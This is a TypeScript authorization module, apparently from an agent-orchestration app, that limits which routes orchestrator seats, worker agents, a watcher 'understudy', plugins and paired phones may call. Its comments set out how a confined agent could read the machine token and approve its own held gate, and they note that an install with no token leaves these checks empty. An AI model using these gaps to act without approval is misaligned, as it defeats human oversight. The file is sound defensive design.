 * `/flight-plan/resume`, which are the person's, a raw Preflight over any file
 * (`/flight-plan/preflight`), a run's Go (`/flight-plan/runs/:id/go`) and
 * `/flight-plan/budget/raise`, which spends more. Go and Launch start an agent,
 * so they also need the power to assign.
 */
const FP_PLAN = /^\/flight-plan\/plans\/fp_[0-9a-f]{16}$/;
const FP_PLAN_VERB = /^\/flight-plan\/plans\/fp_[0-9a-f]{16}\/(preflight|no-go|ask|report|integrate-check|land)$/;
/* A seat acting on a pull request through Polaris: the same acts the person's click makes. A sync or a send leaves the app, so the route turns it into a request the person answers; the route also holds the root to the seat's own project. */
const POLARIS_ACT = /^\/polaris\/items\/\d{1,9}\/(action|beacon\/(send|edit|discard))$/;
/* `worker` links a plan to a worker the seat started, which the seat may only do with the power to assign one. */
/* The local merge: the person, or the project's seat with the power to assign. A worker's credential never reaches it. */
const FP_PLAN_MERGE = /^\/flight-plan\/plans\/fp_[0-9a-f]{16}\/merge-local$/;
const FP_PLAN_STARTS = /^\/flight-plan\/plans\/fp_[0-9a-f]{16}\/(go|launch|worker)$/;
const FP_FINDING = /^\/flight-plan\/runs\/pf_[0-9a-f]{16}\/findings\/F\d{1,3}$/;

export function seatAllows(powers: "speak" | "nudge" | "assign", method: string, pathname: string, seatRoot?: string, trustedAt?: (root: string) => boolean): boolean {
  if (method === "GET" || method === "HEAD") return !FULL_GET.has(pathname);
  if (method === "PATCH") return FP_PLAN.test(pathname);
  /* The flow's own gate (flowaccess.ts) decides whether the seat may write: it
     needs the project's `flow.agentEdit` and the control level. This wall only
     lets the request reach that gate; the route refuses with its sentence. */
  if ((method === "PUT" || method === "DELETE") && pathname === "/flow") return true;
  if (method !== "POST") return false;
  if (pathname === "/flight-plan/plans" || pathname === "/flight-plan/hold" || FP_PLAN_VERB.test(pathname)) return true;
  // Answering a finding can lift the one thing standing between a blocker and
  // an unattended Go in Autopilot, so it needs the power to assign, same as
  // the Go and Launch it unblocks.
  if (FP_PLAN_STARTS.test(pathname) || FP_PLAN_MERGE.test(pathname) || POLARIS_ACT.test(pathname) || FP_FINDING.test(pathname)) return powers === "assign";
  /* The person's switch for THIS project (agents.changeWithoutAsking, held per
     root in agentTrust.ts) hands the chair its own project's policy: the route
     then takes the door's trusted path and writes only that root (index.ts).
     One route, not a widening of the wall: everything else stays as it was. */
  if (pathname === "/orchestration" && seatRoot && trustedAt?.(seatRoot)) return true;
  /* Saying its line and asking the bank are not acts: allowed at every level.
     Seating another orchestrator is NOT on this list at any level — a seat
     that could open seats is a seat that can spend without a ceiling. */
  /* Its own tray is the same kind of thing: `report` writes what an agent
     said, `inbox` hands the seat what is waiting. Draining marks those rows
     read, which is a change — but it is a change to the seat's own post, and a
     chair that may not read its mail is not a chair. */
  if (pathname === "/seat/say" || pathname === "/seat/recall"
    || pathname === "/seat/report" || pathname === "/seat/inbox" || pathname === "/seat/can"
    /* Asking the person for a decision is the opposite of acting without one:
       a seat with no powers at all must still be able to say "this needs you",
       or the only way it has to escalate is to do the thing itself. */
    || pathname === "/seat/need" || pathname === "/seat/need/finish" || pathname === "/seat/need/drop"
    /* Asking for a setting is the same kind of thing: the settings door applies
       only what is low-risk or narrows, and the rest waits for the person. It
       holds the seat to its own project; answering a request is never here. */
    || pathname === "/settings/door") return true;
  if (READ_POST.has(pathname)) return true;
  if (powers === "speak") return false;
  if (SEAT_POST_NUDGE.has(pathname)) return true;
  return powers === "assign" && SEAT_POST_ASSIGN.has(pathname);
}

/**
 * The project a confined caller speaks for — a seat's chair or a worker's own
 * start — never the body's `root`. Undefined for an unconfined caller (the
 * machine token, a plugin, the understudy) and for a seat or worker whose
 * project this server could not resolve at mint time: both read the same as
 * "no project", not as "every project".
 */
export function confinedOwnRoot(caller: Caller | null | undefined): string | undefined {
  if (caller?.principal === "seat") return caller.seat?.root;
  if (caller?.principal === "worker") return caller.workerRoot;
  return undefined;
}

/** Whether this caller is confined to one project at all — a seat or a
 *  worker — whether or not that project could be resolved. */
export function isConfinedCaller(caller: Caller | null | undefined): boolean {
  return caller?.principal === "seat" || caller?.principal === "worker";
}

/*
 * A worker's own `full` scope, narrowed by the acts only a person or a seat
 * may decide: starting, stopping or prompting another agent, and Go, No-go,
 * Launch or resolving a flight-plan finding. Everything a worker's role
 * legitimately calls today — its own status, its report and inbox, the
 * browser relay, a read of its own project's settings or rules — carries no
 * special case here because none of it is in this deny list; `allowed`
 * falls through to the worker's `full` scope for all of it, as it always
 * did. Deny-by-exception, not deny-by-default: the two concrete exploits this
 * closes are both acts that decide what ANOTHER agent or ANOTHER project's
 * plan does next, never a worker's own turn.
 */
const WORKER_DENIED_POST = new Set([
  "/agents/named/start", "/agents/named/stop", "/agents/named/prompt",
  "/agents/named/broadcast", "/agents/named/enlist", "/agents/named/own", "/agents/named/keys", "/agents/named/recwd",
]);
const FP_WORKER_NO_GO = /^\/flight-plan\/plans\/fp_[0-9a-f]{16}\/no-go$/;
function workerAllows(method: string, pathname: string): boolean {
  if (method === "POST" && (
    WORKER_DENIED_POST.has(pathname) || FP_PLAN_STARTS.test(pathname) || FP_FINDING.test(pathname) || FP_WORKER_NO_GO.test(pathname)
  )) return false;
  return scopeAllows("full", scopeNeeded(method, pathname));
}

export function mintUnderstudyToken(): string {
  const t = `us_${randomBytes(24).toString("base64url")}`;
  understudyTokens.add(t);
  return t;
}

export function revokeUnderstudyToken(t: string): void {
  understudyTokens.delete(t);
}

/** How many are live, so a test can prove they do not accumulate. */
export function understudyTokenCount(): number {
  return understudyTokens.size;
}

/**
 * Credentials minted for an enabled plugin, one per running instance.
 *
 * IN MEMORY ONLY, same reasoning as `understudyTokens`: this is not the
 * plugin's identity (that is its name, recorded in plugins.json), it is a
 * live grant that must not survive past the process it was minted for. A
 * restart means every plugin gets a fresh token when it is respawned, not
 * that yesterday's token still opens the door.
 */
const pluginTokens = new Map<string, { scope: Scope; name: string }>();

export function mintPluginToken(scope: Scope, name: string): string {
  const t = `pg_${randomBytes(24).toString("base64url")}`;
  pluginTokens.set(t, { scope, name });
  return t;
}

/** Which plugin holds this token, if any. The `/plugin/self` routes ask this
 *  directly, because on a loopback box with no machine token configured the
 *  global gate never builds a caller at all. */
export function pluginOfRequest(req: Request, url: URL): string | null {
  const t = presented(req, url);
  return t ? pluginTokens.get(t)?.name ?? null : null;
}

export function revokePluginToken(t: string): void {
  pluginTokens.delete(t);
}

/** So a test can prove a disabled plugin's token stops working, not merely
 *  that the process was asked to exit. */
export function pluginTokenCount(): number {
  return pluginTokens.size;
}

export function callerFor(req: Request, url: URL, token: string): Caller | null {
  const provided = presented(req, url);
  if (!provided) return null;
  /*
   * Checked BEFORE the machine token, and it cannot collide: these carry a
   * prefix the machine token never has. Checking after would be equally correct
   * today and would quietly become wrong the first time somebody changed how
   * either one is made.
   */
  if (understudyTokens.has(provided)) {
    return { kind: "machine", scope: "full", principal: "understudy" };
  }
  const seat = seatTokens.get(provided);
  if (seat) return { kind: "machine", scope: "full", principal: "seat", seat };
  const flying = seatFlightTokens.get(provided);
  if (flying) {
    // One use: the credential is spent by the first request that presents it, so a copy read from a process list or a log cannot be replayed.
    seatFlightTokens.delete(provided);
    if (flying.expiresAt <= Date.now()) return null;
    return { kind: "machine", scope: "full", principal: "seat", seat: { root: flying.root, powers: flying.powers }, flightOnly: true };
  }
  // Minted before a restart: gone from `seatTokens`, still a row in the db.
  const persisted = persistedSeatFor(provided);
  if (persisted) return { kind: "machine", scope: "full", principal: "seat", seat: persisted };
  const worker = workerTokens.get(provided) ?? restoredWorkerFor(provided);
  if (worker) {
    // An expired credential is not a credential: drop it and answer null so a
    // token that outlived its turn cannot become the person again.
    if (worker.expiresAt <= Date.now()) {
      revokeWorkerToken(provided);
      return null;
    }
    // `seatcred.ts` mints under this prefix for a browser CLI call, never a
    // shell: narrower than every other worker token, not equal to one, so
    // `allowed` must be able to tell the two apart by more than the name.
    if (worker.name.startsWith("seat-cred:")) {
      return { kind: "machine", scope: "full", principal: "seat-browser", worker: worker.name };
    }
    return { kind: "machine", scope: "full", principal: "worker", worker: worker.name, workerRoot: worker.root };
  }
  const plugin = pluginTokens.get(provided);
  if (plugin) return { kind: "plugin", scope: plugin.scope, plugin: plugin.name };
  if (eq(provided, token)) return { kind: "machine", scope: "full" };
  const device = deviceFor(provided);
  return device ? { kind: "device", scope: device.scope, device } : null;
}

/**
 * A phone may answer what is already asked. It may not drive the machine.
 *
 * Written as *deny by default* on purpose: anything that changes state and is
 * not named below needs `full`, so a route added next month is out of a paired
 * phone's reach until somebody decides otherwise. The reverse default — a list
 * of forbidden routes — fails open every time the list is not updated, and the
 * thing it fails open on is a shell.
 *
 * That leaves two sets of exceptions, both of which exist because this server's
 * verbs do not line up neatly with HTTP's:
 */

/** POSTs that only read. They are POSTs because their argument is a filesystem
 *  path, which has no business in a URL, not because they change anything. */
const READ_POST = new Set(["/git/status", "/git/scan-staged"]);

/**
 * GETs that are not reads. `/terminal/pty` is a WebSocket upgrade, and a
 * browser cannot put a header on one — so it arrives as a GET carrying
 * `?token=`, and a rule that trusted the method would hand a read-only device
 * an interactive root shell. This set is the reason `scopeNeeded` cannot be
 * one line.
 */
const FULL_GET = new Set([
  "/terminal/pty",
  // Imported browsing history. It is a GET, so the method default would hand it
  // to a read-scope phone — but it is the same private data cookieread keeps off
  // HTTP on purpose, not something a paired read-only device should be able to
  // pull. Drive verbs (/browser/open, /browser/read) already need full as POSTs;
  // this brings the history read in line with them.
  "/browser/places/all",
  // What a person typed into a plugin's settings, and what plugins draw. A
  // key or a private repository list is not for another plugin's read token
  // or a paired read-only phone; the plugin itself reads its own over
  // /plugin/self.
  "/plugins/settings",
  "/plugins/panels",
  // The live scenes of those panels, over one socket.
  "/plugins/panels/live",
  // The desktop's notifications, mirrored. Their bodies carry sign-in codes,
  // direct messages and mail previews, and the only switch that turns the
  // mirror off lives in the desk's own UI, so a read-scope credential opening
  // the socket was reading them whatever that switch said. The phone does not
  // use either route; the desk holds the machine token.
  "/notifications",
  "/notifications/capability",
]);

/**
 * What a phone is for.
 *
 * `/gate/decide` is the reason a phone exists at all: an agent is stopped and a
 * person says go. Starting new sessions, the terminal, git write and docker are
 * not here.
 *
 * `/push/subscribe`, `/push/unsubscribe` and `/push/test` were also here, for a
 * device managing its own notifications. Web Push is gone — a phone now hears
 * alerts on the live socket it already holds, which needs no write at all — and
 * a name left in this set after its route is deleted is worse than dead code:
 * this is the file that decides what a paired phone may do, and the next route
 * to be called `/push/test` would inherit an `answer` grant nobody chose for it.
 */
const ANSWER_POST = new Set([
  "/gate/decide",
  /*
   * Answering a settings request an agent is waiting on. The same act as
   * `/gate/decide` and for the same reason: the request already exists, the
   * value was validated by the server, and the answer starts nothing that was
   * not asked for. The person away from the desk is exactly who this is for.
   * The route itself asks `mayAnswerSettingsRequest`, so the grant here is the
   * gate and not the decision.
   */
  "/settings/requests/decide",
  // "I have read this". Moves a badge on the other devices and nothing else:
  // no agent, no repository and nothing on GitHub hears about it. A read-scope
  // credential still only GETs it.
  "/marks",
]);

export function scopeNeeded(method: string, pathname: string): Scope {
  if (FULL_GET.has(pathname)) return "full";
  if (method === "GET" || method === "HEAD") return "read";
  if (READ_POST.has(pathname)) return "read";
  if (ANSWER_POST.has(pathname)) return "answer";
  return "full";
}

/**
 * Every write the understudy has, which in v1 is its own two switches.
 *
 * A *positive* allowlist, and deliberately tiny. The question this set answers
 * is not "which routes should the understudy be kept away from" — that question
 * has no end, and a list of forbidden things fails open on every route added
 * after it was written. The question is "what does something that only watches
 * actually need to POST", and the honest answer is: nothing it does not own.
 * It records what he did and what it would have predicted; it opens no session,
 * sends no key, runs no git, touches no card.
 *
 * Both routes below exist to make it do *less*. `/understudy/mode` moves one
 * class between shadow and off, `/understudy/halt` stops the whole thing. So
 * the worst an understudy credential in the wrong hands can do with either is
 * turn the scoreboard off, which is a property worth keeping when the next
 * route is proposed.
 *
 * `/gate/decide` and `/terminal/tmux/windows` are the two names that are
 * deliberately *not* here, and understudy-allowlist.test.ts asserts both by
 * name rather than by rule. The first is answering as him on a running agent;
 * the second reshapes the person's desk out from under them. Something that can do either
 * has stopped being a watcher, so on the day somebody adds "just let it reply",
 * the failing test is the conversation that should happen first.
 */
export const UNDERSTUDY_POST = new Set([
  "/understudy/mode",
  "/understudy/halt",
]);

/**
 * What the understudy may ask for, decided without ever consulting a scope.
 *
 * Total on purpose: any method that is neither a read nor a named POST is
 * false, so a route invented next month is out of reach before anybody thinks
 * about it — the same deny-by-default `scopeNeeded` uses. The difference, and
 * the reason this is a separate function rather than a rank, is that this one
 * cannot be widened by granting anything, because it never asks what was
 * granted.
 *
 * Reads are allowed wholesale minus FULL_GET, which is the identical carve-out
 * the device rules make and for the identical reason: `/terminal/pty` is a
 * WebSocket upgrade wearing a GET, and an interactive shell handed to the one
 * caller whose entire promise is that it does not act would make the promise a
 * lie. `/git/status` arrives through READ_POST — a read that had to be a POST
 * because its argument is a filesystem path — and the understudy needs it to
 * see which branch a piece of work started on.
 */
export function understudyAllows(method: string, pathname: string): boolean {
  if (method === "GET" || method === "HEAD") return !FULL_GET.has(pathname);
  if (method === "POST") return READ_POST.has(pathname) || UNDERSTUDY_POST.has(pathname);
  return false;
}

/** What index.ts answers with when the understudy is switched on and there is
 *  no token to enforce it with. Shared so the route and the test agree on the
 *  wording, and so the person reading the 409 is told the fix. */
export const UNDERSTUDY_NO_TOKEN_ERROR =
  "the clone cannot be enabled on a server with no auth token: its limits are enforced per-caller, " +
  "and an unauthenticated server never identifies a caller — set AGENTGLASS_TOKEN and restart";

/**
 * Whether this install still owes a token, and therefore whether everything
 * above is load-bearing or decoration.
 *
 * This is the single most dangerous property of the design, so it is written
 * down here rather than left to be found. `resolveToken` returns a null token
 * on the zero-config loopback path — `bun run dev` and any hand-started server
 * — and index.ts guards the whole `callerFor` / `allowed` block behind having
 * one. No token means nothing downstream ever learns *who* is asking, which
 * means `understudyAllows` never runs, which means the understudy is not
 * narrowed on such a box: it is simply absent, and every request arrives as an
 * unidentified local caller with the run of the server, `/gate/decide` included.
 * The allowlist would sit in this file looking exactly as correct as it does
 * now and hold nothing at all.
 *
 * A fence cannot fix that from inside itself, so the refusal happens one level
 * up, at the moment somebody turns the understudy on: index.ts calls this
 * first and answers 409 with UNDERSTUDY_NO_TOKEN_ERROR — a conflict with the
 * state of the install, not a malformed request and not a missing credential.
 * Setting `AGENTGLASS_TOKEN`, or running the packaged desktop app which mints
 * one for its own sidecar, is the whole of the fix.
 *
 * `true` means *there is no token, refuse*. The direction is spelled out
 * because the misreading this invites is "does the understudy require a token —
 * yes, obviously", and the install where that misreading changes the answer is
 * precisely the unauthenticated one.
 */
export function understudyRequiresToken(token: string | null | undefined): boolean {
  return !token;
}

/** `/plugins/panels` (and anything under it: the live socket) and
 *  `/plugins/settings`. A path prefix, not the exact set FULL_GET holds, so a
 *  route added under `/plugins/panels/` is private without anybody remembering
 *  to list it twice. */
export function isDeskPrivatePluginPath(pathname: string): boolean {
  return pathname === "/plugins/settings" || pathname === "/plugins/panels" || pathname.startsWith("/plugins/panels/");
}

/**
 * May this caller read a pull request by a `gh:owner/name` root?
 *
 * Such a root is read with the person's gh token, which sees every repository
 * they can, while every scope here is written against the open project. So it
 * is for a caller that could already do anything here: this machine (null, or
 * the machine token) or a full-scope paired device. A read-only phone, a
 * plugin whatever its scope, the understudy, a seat — and a worker, whose
 * credential is minted by this app to narrow what it reaches — are refused.
 */
export function mayReadForeignRoot(caller: Caller | null): boolean {
  if (caller === null) return true;
  return caller.kind !== "plugin" && caller.scope === "full" && !caller.principal;
}

/** True when this caller may make this request. */
export function allowed(caller: Caller, method: string, pathname: string, trustedAt?: (root: string) => boolean): boolean {
  // First, and returning outright — see `principal` on Caller. The understudy's
  // fence is a different function, not a lower rank, and the two must never be
  // consulted together: an `||` on this line would give back everything the
  // separate function exists to take away.
  if (caller.principal === "understudy") return understudyAllows(method, pathname);
  /* Same rule, same reason: a separate function, never an `||` with the scope
     check — the seat's token says `full` so its reads work, and an `||` here
     would hand back every write this exists to withhold. */
  if (caller.principal === "seat" && caller.flightOnly && !(caller.seat && method === "POST" && (FP_PLAN_VERB.test(pathname) || FP_PLAN_STARTS.test(pathname)))) return false;
  if (caller.principal === "seat") return seatAllows(caller.seat?.powers ?? "speak", method, pathname, caller.seat?.root, trustedAt);
  // A worker's credential is `full` for its reads, and the local merge is not for it: the person or the project's seat only.
  if (caller.principal === "worker" && FP_PLAN_MERGE.test(pathname)) return false;
  /* Same rule, same reason: a worker's `full` scope is narrowed by name, not
     widened — see `workerAllows`. */
  if (caller.principal === "worker") return workerAllows(method, pathname);
  /* Same rule, same reason: this credential was minted for a browser CLI
     call over the seat-cred socket, never a shell or a settings write — the
     only routes it may ever reach are the `/browser/*` relay POSTs those
     CLIs call, whatever `full` would otherwise open. */
  if (caller.principal === "seat-browser") return method === "POST" && pathname.startsWith("/browser/");
  // A plugin's own channel: its panels, its settings, its event queue, its
  // notes. Open at any scope because drawing is not a power over anything
  // else — what it may draw was declared in its manifest and approved, and
  // the handlers check each request against that. Only a plugin token gets
  // here; anybody else asking for `/plugin/self` has no self to be.
  if (caller.kind === "plugin" && (pathname === "/plugin/self" || pathname.startsWith("/plugin/self/"))) return true;
  // What other plugins drew and what people typed into their settings belongs
  // to the desk. Refused by KIND, before the scope check: a manifest may
  // declare `scope: "full"`, and `full` contains every FULL_GET below.
  if (caller.kind === "plugin" && isDeskPrivatePluginPath(pathname)) return false;
  /* Sign-off and the start line grade themselves: an agent, a read device and a
     stranger must all hear the same sentence, and each route asks the answer
     grant before it writes. */
  if (method === "POST" && (pathname === "/manifest/signoff" || pathname === "/manifest/start")) return true;
  return scopeAllows(caller.scope, scopeNeeded(method, pathname));
}

/**
 * A caller holding a credential an agent on this machine cannot mint.
 *
 * `scopeNeeded` answers "is this caller allowed to answer a gate", and for the
 * machine token the answer is yes — `full` contains `answer`, and it has to,
 * because the desk is the machine. That is the right answer to that question
 * and the wrong one to a different question that `/gate/decide` has to ask:
 * *is the thing pressing the button the same thing being held?*
 *
 * The held party is an agent running as this user. It reads
 * `~/.config/agentglass/token` — 0600 is not a wall against a process that is
 * already you — or finds `AGENTGLASS_TOKEN` in its own environment, because a
 * hook it launched needs it there. So the machine token proves the request came
 * from this machine and proves nothing at all about who on it.
 *
 * A device credential is a different fact. It was minted at the desk while
 * somebody looked at the request (pairing.ts), it is stored here only as a
 * hash, it never touches the environment an agent inherits, and it can be taken
 * back on its own. `answer` is the grant that exists for exactly this act — see
 * ANSWER_POST above — so `full` clears it too, on the same widest-first rule
 * every other check uses.
 *
 * A plugin's credential is the machine's problem wearing a scope. It is minted
 * by this server (mintPluginToken), handed to a child process of this server,
 * and sits in that process's environment — the same place an agent's hook finds
 * the machine token. Whatever scope its manifest declared, it fails the question
 * this function asks, so it is refused here whatever `allowed` said.
 *
 * Note what this cannot tell you when no token is configured at all: `caller`
 * is then always null (see resolveToken), so this returns false and the origin
 * half of the check in index.ts is the whole of it.
 */
export function answersFromADevice(caller: Caller | null | undefined): boolean {
  // The understudy is excluded here as well as in `allowed`, and the repetition
  // is the point. `allowed` already refuses it `/gate/decide`, so this line
  // changes no outcome today — it exists because this function is a *second*
  // door onto the same act (mayReleaseAHold in index.ts asks it directly), and
  // a caller that must never press the button should be turned away at both.
  // The day someone gives the understudy an `answer`-scoped credential for some
  // unrelated convenience, this is what stops it releasing its own holds.
  if (caller?.principal === "understudy") return false;
  // A plugin is spelled out too, although `kind === "device"` below already
  // excludes it, for the same reason the understudy is: this is the door, and
  // the caller that was walking through it until the kind existed (see
  // `Caller.kind`) should be refused by name here, not by the shape of an
  // equality that somebody may one day loosen to "any credential that is not
  // the machine's".
  if (caller?.kind === "plugin") return false;
  return caller?.kind === "device" && scopeAllows(caller.scope, "answer");
}

/**
 * May a paired phone answer a Polaris ask, by the ask's type?
 *
 * A sync may come from the phone; a send types into a live session, so only the
 * person at the desk approves one. Written as its own function so the rule can be
 * exercised as behaviour: the branch used to be checked by a regex over
 * index.ts's source, and swapping the argument there kept that check green.
 */
export function phoneMayAnswerPolaris(ask: string | null | undefined, caller: Caller | null | undefined): boolean {
  if (caller?.kind !== "device" || caller.principal) return false;
  if (ask === "beacon-send-on-click") return false;
  return scopeAllows(caller.scope, "answer");
}

/**
 * The request carries the key the desktop app handed this server (desk.ts):
 * the credential for letting a hold go that no process on this machine but the
 * app's own renderer holds. False wherever there is no key.
 */
export function deskKeyOk(req: Request): boolean {
  const key = deskKey();
  const given = req.headers.get(DESK_HEADER) || "";
  return !!key && !!given && eq(given, key);
}
